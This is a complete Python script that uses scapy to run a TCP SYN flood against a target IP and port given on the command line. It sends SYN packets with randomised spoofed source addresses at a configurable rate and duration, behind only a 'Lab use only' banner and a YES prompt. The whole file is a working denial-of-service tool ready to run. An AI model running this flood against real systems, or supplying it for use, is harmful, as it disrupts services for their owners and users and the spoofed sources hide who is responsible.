import random, time, argparse, sys
try:
    from scapy.all import IP, TCP, send, RandIP, conf
    conf.verb = 0
except ImportError:
    print("[ERROR] Run: pip3 install scapy")
    sys.exit(1)

def syn_flood(target_ip, target_port, packet_rate, duration):
    print(f"[ATTACK STARTED] Target: {target_ip}:{target_port} | Rate: {packet_rate}/s | Duration: {duration}s")
    print("Press Ctrl+C to stop\n")
    packets_sent = 0
    start_time = time.time()
    interval = 1.0 / packet_rate
    try:
        while time.time() - start_time < duration:
            loop_start = time.time()
            src_ip = str(RandIP())
            src_port = random.randint(1024, 65535)
            packet = IP(src=src_ip, dst=target_ip) / TCP(sport=src_port, dport=target_port, flags="S", seq=random.randint(0, 2**32-1))
            send(packet, verbose=False)
            packets_sent += 1
            if packets_sent % 50 == 0:
                elapsed = time.time() - start_time
                print(f"  [+] Sent {packets_sent} packets | {elapsed:.1f}s elapsed | {packets_sent/elapsed:.0f} pkt/s")
            elapsed_loop = time.time() - loop_start
            if elapsed_loop < interval:
                time.sleep(interval - elapsed_loop)
    except KeyboardInterrupt:
        print("\n[STOPPED]")
    print(f"\n[DONE] Sent {packets_sent} packets in {time.time()-start_time:.1f}s")

parser = argparse.ArgumentParser()
parser.add_argument("target_ip")
parser.add_argument("--port", type=int, default=8080)
parser.add_argument("--rate", type=int, default=100)
parser.add_argument("--duration", type=int, default=30)
args = parser.parse_args()
print("\n[WARNING] Lab use only!")
if input("Type YES to confirm: ").strip().upper() == "YES":
    syn_flood(args.target_ip, args.port, args.rate, args.duration)
